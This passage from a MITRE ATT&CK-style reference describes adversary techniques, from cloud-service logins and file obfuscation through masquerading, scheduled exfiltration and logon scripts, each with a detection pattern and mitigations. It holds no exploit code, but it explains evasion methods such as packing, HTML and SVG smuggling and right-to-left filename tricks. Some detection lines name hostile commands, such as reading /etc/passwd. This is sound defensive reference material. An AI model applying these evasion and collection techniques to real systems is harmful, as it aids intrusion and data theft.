Many enterprises federate centrally managed user identities to cloud services, allowing users to log in with their domain credentials in order to access the cloud control plane. Similarly, adversaries may connect to available cloud services through the web console or through the cloud command line interface (CLI) (e.g., Cloud API), using commands such as Connect-AZAccount for Azure PowerShell, Connect-MgGraph for Microsoft Graph PowerShell, and gcloud auth login for the Google Cloud CLI.
Detect: Cloud login from atypical geolocation or user-agent string, followed by resource enumeration or infrastructure manipulation using cloud CLI/API
Prevent:
- Multi-factor Authentication: Use multi-factor authentication on cloud services whenever possible.
- Privileged Account Management: Limit the number of high-privileged domain and cloud accounts, and ensure that these are not used for day-to-day operations.
Read more: https://attack.mitre.org/techniques/T1021/007

## T1021.008: Remote Services: Direct Cloud VM Connections
names: t1021.008; direct cloud vm connections
Tactic: lateral movement
Adversaries may leverage Valid Accounts to log directly into accessible cloud hosted compute infrastructure through cloud native methods. Many cloud providers offer interactive connections to virtual infrastructure that can be accessed through the Cloud API, such as Azure Serial Console, AWS EC2 Instance Connect, and AWS System Manager..
Methods of authentication for these connections can include passwords, application access tokens, or SSH keys. These cloud native methods may, by default, allow for privileged access on the host with SYSTEM or root level access.
Adversaries may utilize these cloud native methods to directly access virtual infrastructure and pivot through an environment. These connections typically provide direct console access to the VM rather than the execution of scripts (i.e., Cloud Administration Command).
Detect: Direct login to cloud-hosted virtual machines via cloud-native access methods (e.g., EC2 Instance Connect, Azure Serial Console, SSM), followed by command execution or privilege escalation on the VM
Prevent:
- User Account Management: Limit which users are allowed to access compute infrastructure via cloud native methods.
- Disable or Remove Feature or Program: If direct virtual machine connections are not required for administrative use, disable these connection types where feasible.
Read more: https://attack.mitre.org/techniques/T1021/008

## T1025: Data from Removable Media
names: t1025; data from removable media
Tactic: collection
Adversaries may search connected removable media on computers they have compromised to find files of interest. Sensitive data can be collected from any removable media (optical disk drive, USB memory, etc.) connected to the compromised system prior to Exfiltration. Interactive command shells may be in use, and common functionality within cmd may be used to gather information.
Some adversaries may also use Automated Collection on removable media.
Detect: Adversary mounts external drive to /media or /mnt then accesses or copies targeted data via shell, cp, or tar.
Prevent:
- Data Loss Prevention: Data loss prevention can restrict access to sensitive data and detect sensitive data that is unencrypted.
Read more: https://attack.mitre.org/techniques/T1025

## T1027: Obfuscated Files or Information
names: t1027; obfuscated files or information
Tactic: stealth
Adversaries may attempt to make an executable or file difficult to discover or analyze by encrypting, encoding, or otherwise obfuscating its contents on the system or in transit. This is common behavior that can be used across different platforms and the network to evade defenses.
Payloads may be compressed, archived, or encrypted in order to avoid detection. These payloads may be used during Initial Access or later to mitigate detection. Sometimes a user's action may be required to open and Deobfuscate/Decode Files or Information for User Execution. The user may also be required to input a password to open a password protected compressed/encrypted file that was provided by the adversary. Adversaries may also use compressed or archived scripts, such as JavaScript.
Detect: Detects use of gzip, base64, tar, or openssl in scripts or commands that encode/encrypt files after file staging or system enumeration.
Prevent:
- Audit: Consider periodic review of common fileless storage locations (such as the Registry or WMI repository) to potentially identify abnormal and malicious data.
- Behavior Prevention on Endpoint: On Windows 10+, enable Attack Surface Reduction (ASR) rules to prevent execution of potentially obfuscated payloads.
- User Training: Ensure that a finite amount of ingress points to a software deployment system exist with restricted access for those required to allow and enable newly deployed software.
- Antivirus/Antimalware: Anti-virus can be used to automatically detect and quarantine suspicious files.
Read more: https://attack.mitre.org/techniques/T1027

## T1027.001: Obfuscated Files or Information: Binary Padding
names: t1027.001; binary padding
Tactic: stealth
Adversaries may use binary padding to add junk data and change the on-disk representation of malware. This can be done without affecting the functionality or behavior of a binary, but can increase the size of the binary beyond what some security tools are capable of handling due to file size limitations.
Detect: Detects abnormal creation of binary files with significant size that are subsequently executed or accessed by non-standard users.
Read more: https://attack.mitre.org/techniques/T1027/001

## T1027.002: Obfuscated Files or Information: Software Packing
names: t1027.002; software packing
Tactic: stealth
Adversaries may perform software packing or virtual machine software protection to conceal their code. Software packing is a method of compressing or encrypting an executable. Packing an executable changes the file signature in an attempt to avoid signature-based detection. Most decompression techniques decompress the executable code in memory. Virtual machine software protection translates an executable's original code into a special format that only a special virtual machine can run. A virtual machine is then called to run this code.
Utilities used to perform software packing are called packers. Example packers are MPRESS and UPX. A more comprehensive list of known packers is available, but adversaries may create their own packing techniques that do not leave the same artifacts as well-known packers to evade defenses.
Detect: Correlates ELF file execution with high-entropy writable memory segments and self-modifying code patterns.
Prevent:
- Antivirus/Antimalware: Employ heuristic-based malware detection.
Read more: https://attack.mitre.org/techniques/T1027/002

## T1027.003: Obfuscated Files or Information: Steganography
names: t1027.003; steganography
Tactic: stealth
Adversaries may use steganography techniques in order to prevent the detection of hidden information. Steganographic techniques can be used to hide data in digital media such as images, audio tracks, video clips, or text files.
Duqu was an early example of malware that used steganography. It encrypted the gathered information from a victim's system and hid it within an image before exfiltrating the image to a C2 server.
By the end of 2017, a threat group used Invoke-PSImage to hide PowerShell commands in an image file (.png) and execute the code on a victim's system. In this particular case the PowerShell code downloaded another obfuscated script to gather intelligence from the victim's machine and communicate it back to the adversary.
Detect: Detects access to media files followed by execution of scripts (bash, Python, etc.) referencing those same files, or outbound traffic triggered shortly after file read.
Read more: https://attack.mitre.org/techniques/T1027/003

## T1027.004: Obfuscated Files or Information: Compile After Delivery
names: t1027.004; compile after delivery
Tactic: stealth
Adversaries may attempt to make payloads difficult to discover and analyze by delivering files to victims as uncompiled code. Text-based source code files may subvert analysis and scrutiny from protections targeting executables/binaries. These payloads will need to be compiled before execution; typically via native utilities such as ilasm.exe, csc.exe, or GCC/MinGW.
Source code payloads may also be encrypted, encoded, and/or embedded within other files, such as those delivered as a Phishing. Payloads may also be delivered in formats unrecognizable and inherently benign to the native OS (ex: EXEs on macOS/Linux) before later being (re)compiled into a proper executable binary with a bundled compiler and execution framework.
Detect: Detects GCC or Clang invoked on suspicious file paths (e.g., /tmp/, ~/Downloads) with output to executable binaries, followed by execution or outbound traffic from these binaries.
Read more: https://attack.mitre.org/techniques/T1027/004

## T1027.005: Obfuscated Files or Information: Indicator Removal from Tools
names: t1027.005; indicator removal from tools
Tactic: stealth
Adversaries may remove indicators from tools if they believe their malicious tool was detected, quarantined, or otherwise curtailed. They can modify the tool by removing the indicator and using the updated version that is no longer detected by the target's defensive systems or subsequent targets that may use similar systems.
A good example of this is when malware is detected with a file signature and quarantined by anti-virus software. An adversary who can determine that the malware was quarantined because of its file signature may modify the file to explicitly avoid that signature, and then re-use the malware.
Detect: Detection of anti-malware quarantining or flagging a tool, followed by a new binary written to disk with a similar function or name and a resumed process chain.
Read more: https://attack.mitre.org/techniques/T1027/005

## T1027.006: Obfuscated Files or Information: HTML Smuggling
names: t1027.006; html smuggling
Tactic: stealth
Adversaries may smuggle data and files past content filters by hiding malicious payloads inside of seemingly benign HTML files. HTML documents can store large binary objects known as JavaScript Blobs (immutable data that represents raw bytes) that can later be constructed into file-like objects. Data may also be stored in Data URLs, which enable embedding media type or MIME files inline of HTML documents. HTML5 also introduced a download attribute that may be used to initiate file downloads.
Detect: Detection of browser-based downloads from HTML sources that trigger file creation in temp or user directories followed by execution of new files within short timeframes and suspicious parent-child lineage.
Prevent:
- Application Isolation and Sandboxing: Use Browser Extensions or Built-in Security Tools that:
Read more: https://attack.mitre.org/techniques/T1027/006

## T1027.007: Obfuscated Files or Information: Dynamic API Resolution
names: t1027.007; dynamic api resolution
Tactic: stealth
Adversaries may obfuscate then dynamically resolve API functions called by their malware in order to conceal malicious functionalities and impair defensive analysis. Malware commonly uses various Native API functions provided by the OS to perform various tasks such as those involving processes, files, and other system artifacts.
API functions called by malware may leave static artifacts such as strings in payload files. Defensive analysts may also uncover which functions a binary file may execute via an import address table (IAT) or other structures that help dynamically link calling code to the shared modules that provide functions.
Detect: Behavioral chain involving suspicious use of GetProcAddress and LoadLibrary following memory allocation and manual mapping, often paired with low entropy strings, abnormal API use without static import tables, or delayed module load behaviors.
Read more: https://attack.mitre.org/techniques/T1027/007

## T1027.008: Obfuscated Files or Information: Stripped Payloads
names: t1027.008; stripped payloads
Tactic: stealth
Adversaries may attempt to make a payload difficult to analyze by removing symbols, strings, and other human readable information. Scripts and executables may contain variable names and other strings that help developers document code functionality. Symbols are often created by an operating system’s linker when executable payloads are compiled. Reverse engineers use these symbols and strings to analyze code and to identify functionality in payloads.
Detect: Executable or binary files created without symbol tables or with stripped sections, especially by non-user shell processes or compilers invoked outside standard dev paths.
Read more: https://attack.mitre.org/techniques/T1027/008

## T1027.009: Obfuscated Files or Information: Embedded Payloads
names: t1027.009; embedded payloads
Tactic: stealth
Adversaries may embed payloads within other files to conceal malicious content from defenses. Otherwise seemingly benign files (such as scripts and executables) may be abused to carry and obfuscate malicious payloads and content. In some cases, embedded payloads may also enable adversaries to Subvert Trust Controls by not impacting execution controls such as digital signatures and notarization tickets.
Adversaries may embed payloads in various file formats to hide payloads. This is similar to Steganography, though does not involve weaving malicious content into specific bytes and patterns related to legitimate digital media formats.
For example, adversaries have been observed embedding payloads within or as an overlay of an otherwise benign binary. Adversaries have also been observed nesting payloads (such as executables and run-only scripts) inside a file of the same format.
Detect: Detection of shell scripts, ELF binaries, or archives containing embedded secondary payloads, self-extracting components, or unusual compression behavior during runtime.
Prevent:
- Antivirus/Antimalware: Anti-virus can be used to automatically detect and quarantine suspicious files.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent execution of potentially obfuscated scripts.
Read more: https://attack.mitre.org/techniques/T1027/009

## T1027.010: Obfuscated Files or Information: Command Obfuscation
names: t1027.010; command obfuscation
Tactic: stealth
Adversaries may obfuscate content during command execution to impede detection. Command-line obfuscation is a method of making strings and patterns within commands and scripts more difficult to signature and analyze. This type of obfuscation can be included within commands executed by delivered payloads (e.g., Phishing and Drive-by Compromise) or interactively via Command and Scripting Interpreter.
Detect: Detection of shell commands that leverage encoded execution, command chaining, excessive piping, or unusual token patterns indicative of obfuscation.
Prevent:
- Behavior Prevention on Endpoint: On Windows 10+, enable Attack Surface Reduction (ASR) rules to block execution of potentially obfuscated scripts.
- Antivirus/Antimalware: Consider utilizing the Antimalware Scan Interface (AMSI) on Windows 10+ to analyze commands after being processed/interpreted.
Read more: https://attack.mitre.org/techniques/T1027/010

## T1027.011: Obfuscated Files or Information: Fileless Storage
names: t1027.011; fileless storage
Tactic: stealth
Adversaries may store data in "fileless" formats to conceal malicious activity from defenses. Fileless storage can be broadly defined as any format other than a file. Common examples of non-volatile fileless storage in Windows systems include the Windows Registry, event logs, or WMI repository. Shared memory directories on Linux systems (/dev/shm, /run/shm, /var/run, and /var/lock) and volatile directories on Network Devices (/tmp and /volatile) may also be considered fileless storage, as files written to these directories are mapped directly to RAM and not stored on the disk.
Detect: Detects usage of shared memory directories (/dev/shm, /run/shm) for temporary storage of obfuscated, encoded, or executable data without persistence to disk.
Prevent:
- Audit: Consider periodic review of common fileless storage locations (such as the Registry or WMI repository) to potentially identify abnormal and malicious data.
Read more: https://attack.mitre.org/techniques/T1027/011

## T1027.012: Obfuscated Files or Information: LNK Icon Smuggling
names: t1027.012; lnk icon smuggling
Tactic: stealth
Adversaries may smuggle commands to download malicious payloads past content filters by hiding them within otherwise seemingly benign windows shortcut files. Windows shortcut files (.LNK) include many metadata fields, including an icon location field (also known as the IconEnvironmentDataBlock) designed to specify the path to an icon file that is to be displayed for the LNK file within a host directory.
Adversaries may abuse this LNK metadata to download malicious payloads. For example, adversaries have been observed using LNK files as phishing payloads to deliver malware. Once invoked (e.g., Malicious File), payloads referenced via external URLs within the LNK icon location field may be downloaded. These files may also then be invoked by Command and Scripting Interpreter/System Binary Proxy Execution arguments within the target path field of the LNK.
Detect: Correlates LNK file execution with embedded resource extraction or suspicious network activity following initial launch, often leading to payload delivery via disguised icons.
Prevent:
- Antivirus/Antimalware: Use signatures or heuristics to detect malicious LNK and subsequently downloaded files.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent execution of potentially obfuscated scripts or payloads.
Read more: https://attack.mitre.org/techniques/T1027/012

## T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
names: t1027.013; encrypted/encoded file
Tactic: stealth
Adversaries may encrypt or encode files to obfuscate strings, bytes, and other specific patterns to impede detection. Encrypting and/or encoding file content aims to conceal malicious artifacts within a file used in an intrusion. Many other techniques, such as Software Packing, Steganography, and Embedded Payloads, share this same broad objective. Encrypting and/or encoding files could lead to a lapse in detection of static signatures, only for this malicious content to be revealed (i.e., Deobfuscate/Decode Files or Information) at the time of execution/use.
This type of file obfuscation can be applied to many file artifacts present on victim hosts, such as malware log/configuration and payload files. Files can be encrypted with a hardcoded or user-supplied key, as well as otherwise obfuscated using standard encoding schemes such as Base64.
Detect: Detection of suspicious use of shell utilities or scripts that decode or decrypt a payload and execute it without writing to disk.
Prevent:
- Antivirus/Antimalware: Anti-virus can be used to automatically detect and quarantine suspicious files, including those with high entropy measurements or with otherwise potentially malicious signs of obfuscation.
- Behavior Prevention on Endpoint: On Windows 10+, enable Attack Surface Reduction (ASR) rules to block execution of potentially obfuscated scripts.
Read more: https://attack.mitre.org/techniques/T1027/013

## T1027.014: Obfuscated Files or Information: Polymorphic Code
names: t1027.014; polymorphic code
Tactic: stealth
Adversaries may utilize polymorphic code (also known as metamorphic or mutating code) to evade detection. Polymorphic code is a type of software capable of changing its runtime footprint during code execution. With each execution of the software, the code is mutated into a different version of itself that achieves the same purpose or objective as the original. This functionality enables the malware to evade traditional signature-based defenses, such as antivirus and antimalware tools.
Other obfuscation techniques can be used in conjunction with polymorphic code to accomplish the intended effects, including using mutation engines to conduct actions such as Software Packing, Command Obfuscation, or Encrypted/Encoded File.
Detect: Detects files or processes where execution results in frequent re-creation or modification of ELF binaries or interpreter scripts, often using chmod + execve with abnormal entropy.
Prevent:
- Behavior Prevention on Endpoint: On Windows 10+, enable Attack Surface Reduction (ASR) rules to prevent execution of potentially obfuscated payloads
- Antivirus/Antimalware: Anti-virus can be used to automatically detect and quarantine suspicious files.
Read more: https://attack.mitre.org/techniques/T1027/014

## T1027.015: Obfuscated Files or Information: Compression
names: t1027.015
Tactic: stealth
Adversaries may use compression to obfuscate their payloads or files. Compressed file formats such as ZIP, gzip, 7z, and RAR can compress and archive multiple files together to make it easier and faster to transfer files. In addition to compressing files, adversaries may also compress shellcode directly - for example, in order to store it in a Windows Registry key (i.e., Fileless Storage).
In order to further evade detection, adversaries may combine multiple ZIP files into one archive. This process of concatenation creates an archive that appears to be a single archive but in fact contains the central directories of the embedded archives. Some ZIP readers, such as 7zip, may not be able to identify concatenated ZIP files and miss the presence of the malicious payload.
Detect: Detects sequential command-line compression utilities (e.g., gzip, tar, zip, 7z) followed by execution of unpacked files, especially in temp directories or under non-standard locations like /dev/shm or /tmp with ELF binaries.
Prevent:
- Antivirus/Antimalware: Anti-virus can be used to automatically detect and quarantine suspicious files.
Read more: https://attack.mitre.org/techniques/T1027/015

## T1027.016: Obfuscated Files or Information: Junk Code Insertion
names: t1027.016; junk code insertion
Tactic: stealth
Adversaries may use junk code / dead code to obfuscate a malware’s functionality. Junk code is code that either does not execute, or if it does execute, does not change the functionality of the code. Junk code makes analysis more difficult and time-consuming, as the analyst steps through non-functional code instead of analyzing the main code. It also may hinder detections that rely on static code analysis due to the use of benign functionality, especially when combined with Compression or Software Packing.
No-Operation (NOP) instructions are an example of dead code commonly used in x86 assembly language. They are commonly used as the 0x90 opcode. When NOPs are added to malware, the disassembler may show the NOP instructions, leading to the analyst needing to step through them.
Detect: Detects ELF binaries written to disk that demonstrate anomalous file size or entropy, quickly followed by execution or memory region writes into remote processes (e.g., using ptrace).
Prevent:
- Antivirus/Antimalware: Anti-virus can be used to automatically detect and quarantine suspicious files.
Read more: https://attack.mitre.org/techniques/T1027/016

## T1027.017: Obfuscated Files or Information: SVG Smuggling
names: t1027.017; svg smuggling
Tactic: stealth
Adversaries may smuggle data and files past content filters by hiding malicious payloads inside of seemingly benign SVG files. SVGs, or Scalable Vector Graphics, are vector-based image files constructed using XML. As such, they can legitimately include <script> tags that enable adversaries to include malicious JavaScript payloads. However, SVGs may appear less suspicious to users than other types of executable files, as they are often treated as image files.
SVG smuggling can take a number of forms. For example, threat actors may include content that:
* Assembles malicious payloads
* Downloads malicious payloads
* Redirects users to malicious websites
* Displays interactive content to users, such as fake login forms and download buttons.
Detect: Detects downloaded SVG files followed by execution of browser processes or tools like xdg-open, and rapid follow-on network connections or process spawns to interpreters like python or bash.
Prevent:
- Application Isolation and Sandboxing: Browser sandboxes can be used to mitigate some of the impact of exploitation, but sandbox escapes may still exist.
Read more: https://attack.mitre.org/techniques/T1027/017

## T1027.018: Obfuscated Files or Information: Invisible Unicode
names: t1027.018; invisible unicode
Tactic: stealth
Adversaries may abuse invisible or non-printing Unicode characters to conceal malicious content within files, scripts, or text. By inserting characters that do not visibly render, adversaries may hide data, alter how content is interpreted, or make malicious code appear as benign text or whitespace. Adversaries may encode these malicious payloads, using binary, Base64, or custom schemes, to be reconstructed at runtime through scripting features such as JavaScript Proxy traps, eval(), or other dynamic execution methods. This technique enables adversaries to evade visual inspection and basic static analysis by hiding malicious encoded content in innocuous text.
Detect: Detection identifies execution of scripts containing high concentrations of invisible Unicode characters followed by decoding or interpretation behaviors (e.g., base64 decode, eval) and subsequent process or network activity.
Read more: https://attack.mitre.org/techniques/T1027/018

## T1029: Scheduled Transfer
names: t1029; scheduled transfer
Tactic: exfiltration
Adversaries may schedule data exfiltration to be performed only at certain times of day or at certain intervals. This could be done to blend traffic patterns with normal activity or availability.
When scheduled exfiltration is used, other exfiltration techniques likely apply as well to transfer the information out of the network, such as Exfiltration Over C2 Channel or Exfiltration Over Alternative Protocol.
Detect: Detection of cron-based or script-based recurring transfers where the same script, user, or destination reappears at predictable intervals.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary command and control infrastructure and malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1029

## T1030: Data Transfer Size Limits
names: t1030; data transfer size limits
Tactic: exfiltration
An adversary may exfiltrate data in fixed size chunks instead of whole files or limit packet sizes below certain thresholds. This approach may be used to avoid triggering network data transfer threshold alerts.
Detect: Outbound connections from non-network-facing processes repeatedly send similarly sized payloads within uniform time intervals.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary command and control infrastructure and malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1030

## T1033: System Owner/User Discovery
names: t1033; system owner/user discovery
Tactic: discovery
Adversaries may attempt to identify the primary user, currently logged in user, set of users that commonly uses a system, or whether a user is actively using the system. They may do this, for example, by retrieving account usernames or by using OS Credential Dumping. The information may be collected in a number of different ways using other Discovery techniques, because user and username details are prevalent throughout a system and include running process ownership, file/directory ownership, session information, and system logs. Adversaries may use the information from System Owner/User Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Detect: Adversary runs commands like whoami, id, w, or cat /etc/passwd from non-interactive or scripting contexts to enumerate system user details.
Read more: https://attack.mitre.org/techniques/T1033

## T1036: Masquerading
names: t1036; masquerading
Tactic: stealth
Adversaries may attempt to manipulate features of their artifacts to make them appear legitimate or benign to users and/or security tools. Masquerading occurs when the name or location of an object, legitimate or malicious, is manipulated or abused for the sake of evading defenses and observation. This may include manipulating file metadata, tricking users into misidentifying the file type, and giving legitimate task or service names.
Renaming abusable system utilities to evade security monitoring is also a form of Masquerading.
Detect: Adversary drops renamed binaries in uncommon directories (e.g., /tmp, /dev/shm) or uses special characters in names (e.g., trailing space, Unicode RLO).
Prevent:
- Audit: Audit user accounts to ensure that each one has a defined purpose.
- User Account Management: Consider defining and enforcing a naming convention for user accounts to more easily spot generic account names that do not fit the typical schema.
- User Training: Train users not to open email attachments or click unknown links (URLs).
- Code Signing: Require signed binaries.
Read more: https://attack.mitre.org/techniques/T1036

## T1036.001: Masquerading: Invalid Code Signature
names: t1036.001; invalid code signature
Tactic: stealth
Adversaries may attempt to mimic features of valid code signatures to increase the chance of deceiving a user, analyst, or tool. Code signing provides a level of authenticity on a binary from the developer and a guarantee that the binary has not been tampered with. Adversaries can copy the metadata and signature information from a signed program, then use it as a template for an unsigned program. Files with invalid code signatures will fail digital signature validation checks, but they may appear more legitimate to users and security tools may improperly handle these files.
Unlike Code Signing, this activity will not result in a valid signature.
Detect: Execution of binaries with invalid digital signatures, where metadata claims code is signed but validation fails.
Prevent:
- Code Signing: Require signed binaries.
Read more: https://attack.mitre.org/techniques/T1036/001

## T1036.002: Masquerading: Right-to-Left Override
names: t1036.002; right-to-left override
Tactic: stealth
Adversaries may abuse the right-to-left override (RTLO or RLO) character (U+202E) to disguise a string and/or file name to make it appear benign. RTLO is a non-printing Unicode character that causes the text that follows it to be displayed in reverse. For example, a Windows screensaver executable named March 25 \u202Excod.scr will display as March 25 rcs.docx. A JavaScript file named photo_high_re\u202Egnp.js will be displayed as photo_high_resj.png.
Detect: Execution of user-downloaded or created scripts with hidden extensions due to RTLO character insertion in filename, often present in desktop environments or phishing campaigns.
Read more: https://attack.mitre.org/techniques/T1036/002

## T1036.003: Masquerading: Rename Legitimate Utilities
names: t1036.003; rename legitimate utilities
Tactic: stealth
Adversaries may rename legitimate / system utilities to try to evade security mechanisms concerning the usage of those utilities. Security monitoring and control mechanisms may be in place for legitimate utilities adversaries are capable of abusing, including both built-in binaries and tools such as PSExec, AutoHotKey, and IronPython. It may be possible to bypass those security mechanisms by renaming the utility prior to utilization (ex: rename rundll32.exe). An alternative case occurs when a legitimate utility is copied or moved to a different directory and renamed to avoid detections based on these utilities executing from non-standard paths.
Detect: Execution of renamed common utilities (e.g., bash, nc, python, sh) from atypical directories or with names intended to deceive defenders or EDRs.
Prevent:
- Restrict File and Directory Permissions: Use file system access controls to protect folders such as C:\Windows\System32.
Read more: https://attack.mitre.org/techniques/T1036/003

## T1036.004: Masquerading: Masquerade Task or Service
names: t1036.004; masquerade task or service
Tactic: stealth
Adversaries may attempt to manipulate the name of a task or service to make it appear legitimate or benign. Tasks/services executed by the Task Scheduler or systemd will typically be given a name and/or description. Windows services will have a service name as well as a display name. Many benign tasks and services exist that have commonly associated names. Adversaries may give tasks or services names that are similar or identical to those of legitimate ones.
Tasks or services contain other fields, such as a description, that adversaries may attempt to make appear legitimate.
Detect: Creation or modification of systemd service units or cron jobs using deceptive naming and untrusted command paths, often followed by lateral network activity or privilege escalation.
Read more: https://attack.mitre.org/techniques/T1036/004

## T1036.005: Masquerading: Match Legitimate Resource Name or Location
names: t1036.005; match legitimate resource name or location
Tactic: stealth
Adversaries may match or approximate the name or location of legitimate files, Registry keys, or other resources when naming/placing them. This is done for the sake of evading defenses and observation.
This may be done by placing an executable in a commonly trusted directory (ex: under System32) or giving it the name of a legitimate, trusted program (ex: svchost.exe). Alternatively, a Windows Registry key may be given a close approximation to a key used by a legitimate program. In containerized environments, a threat actor may create a resource in a trusted namespace or one that matches the naming convention of a container pod or cluster.
Detect: Detects renamed binaries or scripts placed into trusted paths like /usr/bin or /lib with mismatched metadata or unexpected creation/modification times.
Prevent:
- Restrict File and Directory Permissions: Use file system access controls to protect folders such as C:\Windows\System32.
- Execution Prevention: Use tools that restrict program execution via application control by attributes other than file name for common operating system utilities that are needed.
- Code Signing: Require signed binaries and images.
Read more: https://attack.mitre.org/techniques/T1036/005

## T1036.006: Masquerading: Space after Filename
names: t1036.006; space after filename
Tactic: stealth
Adversaries can hide a program's true filetype by changing the extension of a file. With certain file types (specifically this does not work with .app extensions), appending a space to the end of a filename will change how the file is processed by the operating system.
For example, if there is a Mach-O executable file called evil.bin, when it is double clicked by a user, it will launch Terminal.app and execute. If this file is renamed to evil.txt, then when double clicked by a user, it will launch with the default text editing application (not executing the binary). However, if the file is renamed to evil.txt (note the space at the end), then when double clicked by a user, the true file type is determined by the OS and handled appropriately and the binary will be executed.
Detect: Detection of file execution where the file name contains a trailing space to masquerade as a known executable.
Read more: https://attack.mitre.org/techniques/T1036/006

## T1036.007: Masquerading: Double File Extension
names: t1036.007; double file extension
Tactic: stealth
Adversaries may abuse a double extension in the filename as a means of masquerading the true file type. A file name may include a secondary file type extension that may cause only the first extension to be displayed (ex: File.txt.exe may render in some views as just File.txt). However, the second extension is the true file type that determines how the file is opened and executed. The real file extension may be hidden by the operating system in the file browser (ex: explorer.exe), as well as in any software configured using or similar to the system’s policies.
Detect: Detects adversary behavior where a file with a benign-looking first extension (e.g., .txt, .jpg) ends with a dangerous second extension (e.g., .exe, .scr), and is subsequently executed.
Prevent:
- User Training: Train users to look for double extensions in filenames, and in general use training as a way to bring awareness to common phishing and spearphishing techniques and how to raise suspicion for potentially malicious events.
- Operating System Configuration: Disable the default to “hide file extensions for known file types” in Windows OS.
Read more: https://attack.mitre.org/techniques/T1036/007

## T1036.008: Masquerading: Masquerade File Type
names: t1036.008; masquerade file type
Tactic: stealth
Adversaries may masquerade malicious payloads as legitimate files through changes to the payload's formatting, including the file’s signature, extension, icon, and contents. Various file types have a typical standard format, including how they are encoded and organized. For example, a file’s signature (also known as header or magic bytes) is the beginning bytes of a file and is often used to identify the file’s type. For example, the header of a JPEG file is 0xFF 0xD8 and the file extension is either .JPE, .JPEG or .JPG.
Adversaries may edit the header’s hex code and/or the file extension of a malicious payload in order to bypass file validation checks and/or input sanitization. This behavior is commonly used when payload files are transferred (e.g., Ingress Tool Transfer) and stored (e.g., Upload Malware) so that adversaries may move their malware without triggering detections.
Detect: Detects when a script or binary is named with misleading or benign-looking extensions (.jpg, .doc) and is then executed via command line or a scheduled task.
Prevent:
- Behavior Prevention on Endpoint: Implement security controls on the endpoint, such as a Host Intrusion Prevention System (HIPS), to identify and prevent execution of files with mismatching file signatures.
- Antivirus/Antimalware: Anti-virus can be used to automatically quarantine suspicious files.
- Execution Prevention: Ensure that input sanitization is performed and that files are validated properly before execution; furthermore, implement a strict allow list to ensure that only authorized file types are processed.
Read more: https://attack.mitre.org/techniques/T1036/008

## T1036.009: Masquerading: Break Process Trees
names: t1036.009; break process trees
Tactic: stealth
An adversary may attempt to evade process tree-based analysis by modifying executed malware's parent process ID (PPID). If endpoint protection software leverages the “parent-child" relationship for detection, breaking this relationship could result in the adversary’s behavior not being associated with previous process tree activity. On Unix-based systems breaking this process tree is common practice for administrators to execute software using scripts and programs.
Detect: Detects anomalous process execution patterns where a process's parent terminates quickly after process creation or is re-parented to 'init' (PID 1), often indicating double-fork or daemon-style detachment.
Read more: https://attack.mitre.org/techniques/T1036/009

## T1036.010: Masquerading: Masquerade Account Name
names: t1036.010; masquerade account name
Tactic: stealth
Adversaries may match or approximate the names of legitimate accounts to make newly created ones appear benign. This will typically occur during Create Account, although accounts may also be renamed at a later date. This may also coincide with Account Access Removal if the actor first deletes an account before re-creating one with the same name.
Often, adversaries will attempt to masquerade as service accounts, such as those associated with legitimate software, data backups, or container cluster management. They may also give accounts generic, trustworthy names, such as “admin”, “help”, or “root.” Sometimes adversaries may model account names off of those already existing in the system, as a follow-on behavior to Account Discovery.
Detect: Detects creation or renaming of accounts with names that closely match known service, root, or admin accounts.
Prevent:
- Audit: Audit user accounts to ensure that each one has a defined purpose.
- User Account Management: Consider defining and enforcing a naming convention for user accounts to more easily spot generic account names that do not fit the typical schema.
Read more: https://attack.mitre.org/techniques/T1036/010

## T1036.011: Masquerading: Overwrite Process Arguments
names: t1036.011; overwrite process arguments
Tactic: stealth
Adversaries may modify a process's in-memory arguments to change its name in order to appear as a legitimate or benign process. On Linux, the operating system stores command-line arguments in the process’s stack and passes them to the main() function as the argv array. The first element, argv0, typically contains the process name or path - by default, the command used to actually start the process (e.g., cat /etc/passwd). By default, the Linux /proc filesystem uses this value to represent the process name. The /proc/<PID>/cmdline file reflects the contents of this memory, and tools like ps use it to display process information. Since arguments are stored in user-space memory at launch, this modification can be performed without elevated privileges.
Detect: Detects adversary behavior where the command-line arguments of a running process are overwritten in memory to spoof the process name, typically replacing it with a benign or misleading string.
Read more: https://attack.mitre.org/techniques/T1036/011

## T1036.012: Masquerading: Browser Fingerprint
names: t1036.012; browser fingerprint
Tactic: stealth
Adversaries may attempt to blend in with legitimate traffic by spoofing browser and system attributes like operating system, system language, platform, user-agent string, resolution, time zone, etc. The HTTP User-Agent request header is a string that lets servers and network peers identify the application, operating system, vendor, and/or version of the requesting user agent.
Adversaries may gather this information through System Information Discovery or by users navigating to adversary-controlled websites, and then use that information to craft their web traffic to evade defenses.
Detect: Detection of HTTP outbound requests with inconsistent or spoofed User-Agent headers from command-line tools (e.g., curl, wget, python requests) following interactive user shells or scheduled jobs outside of normal user session behavior.
Prevent:
- Audit: Review and limit the fingerprinting surface to only necessary information on each browser to make the browser less unique.
Read more: https://attack.mitre.org/techniques/T1036/012

## T1037: Boot or Logon Initialization Scripts
names: t1037; boot or logon initialization scripts
Tactic: persistence, privilege escalation
Adversaries may use scripts automatically executed at boot or logon initialization to establish persistence. Initialization scripts can be used to perform administrative functions, which may often execute other programs or send information to an internal logging server. These scripts can vary based on operating system and whether applied locally or remotely.
Adversaries may use these scripts to maintain persistence on a single system. Depending on the access configuration of the logon scripts, either local credentials or an administrator account may be necessary.
An adversary may also be able to escalate their privileges since some boot or logon initialization scripts run with higher privileges.
Detect: Detection of changes or execution of shell initialization scripts like .bashrc, .profile, or /etc/profile for persistence.
Prevent:
- Restrict Registry Permissions: Ensure proper permissions are set for Registry hives to prevent users from modifying keys for logon scripts that may lead to persistence.
- Restrict File and Directory Permissions: Restrict write access to logon scripts to specific administrators.
Read more: https://attack.mitre.org/techniques/T1037

## T1037.001: Boot or Logon Initialization Scripts: Logon Script (Windows)
names: t1037.001; logon script (windows)
Tactic: persistence, privilege escalation
